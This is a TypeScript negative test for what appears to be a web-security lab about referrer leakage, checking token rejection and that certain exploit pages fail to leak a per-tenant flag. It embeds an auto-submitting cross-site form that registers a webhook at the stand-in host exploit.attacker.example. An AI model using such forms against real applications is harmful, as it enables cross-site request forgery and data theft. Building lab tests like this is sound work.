import { assert, type Ctx } from '../../cli/harness.ts';
const deliver = async (c: Awaited<ReturnType<Ctx['enter']>>, page: string, url?: string) => {
  await c.post('/exploit-server', { html: page });
  return c.post('/exploit-server/deliver', url ? { url } : {});
};
const submit =
  '<form method="post" action="https://app.northwind.example/hooks"><input name="url" value="https://exploit.attacker.example/hook"></form><script>document.forms[0].submit()</script>';

export default async function negative(ctx: Ctx) {
  const anon = ctx.anon();
  assert((await anon.get('/workbench')).status === 401, 'anonymous request must be rejected');
  assert((await anon.get('/enter')).status === 401, '/enter without token');
  assert(
    (await anon.get('/enter?token=' + ctx.forgeToken('wrong-secret', 'u_x'))).status === 401,
    'forged token',
  );

  const c = await ctx.enter('u_normal');
  const clean = (r: { text: string }, what: string) =>
    assert(
      !r.text.includes(ctx.flag('u_normal')),
      what + ' must not reveal the flag: ' + r.text.slice(0, 600),
    );
  clean(await c.get('/workbench'), 'workbench');
  await deliver(c, submit);
  clean(await c.get('/objective'), 'default referrer policy');
  await deliver(c, '<meta name=referrer content=no-referrer>' + submit);
  clean(await c.get('/objective'), 'referrer removed');
  await deliver(c, '<meta name=referrer content=unsafe-url>' + submit);
  clean(await c.get('/objective'), 'full referrer without the host in it');
  assert(ctx.flag('u_normal') !== ctx.flag('u_other'), 'flags differ per tenant');
}
